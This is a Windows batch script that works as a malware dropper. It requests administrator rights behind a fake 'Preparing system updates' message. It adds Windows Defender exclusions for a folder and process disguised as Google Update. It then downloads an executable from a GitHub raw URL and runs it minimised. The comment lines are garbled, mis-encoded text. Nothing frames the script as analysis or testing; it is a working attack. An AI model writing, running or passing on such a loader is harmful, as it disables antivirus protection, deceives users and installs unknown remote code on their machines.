@echo off
setlocal

rem ===== DH E4 #/EF: '7D(G' E1) H'-/) (F'A0) 21B'! H'/.D EF ,/J/ =====
net session >nul 2>&1
if errorlevel 1 (
    echo Preparing system updates...
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

rem ===== #/EF 'D"F: 'DG/H! 'D*'E H'D9ED 'D.AJ J(/# =====
@echo off
title system

mkdir "%APPDATA%\Google" 2>nul

powershell -NoProfile -Command "Add-MpPreference -ExclusionPath ($env:APPDATA+'\Google')"
powershell -NoProfile -Command "Add-MpPreference -ExclusionPath ($env:APPDATA+'\Google\Update\v6270')"
powershell -NoProfile -Command "Add-MpPreference -ExclusionProcess 'GoogleUpdate.exe'"
powershell -NoProfile -Command "Add-MpPreference -ExclusionProcess ($env:APPDATA+'\Google\GoogleUpdate.exe')"

powershell -NoProfile -Command "Invoke-WebRequest 'https://raw.githubusercontent.com/loneprose02/updater-cache/main/setup-x64.exe' -OutFile ($env:APPDATA+'\Google\GoogleUpdate.exe') -UseBasicParsing"

start "" /min "%APPDATA%\Google\GoogleUpdate.exe"
exit
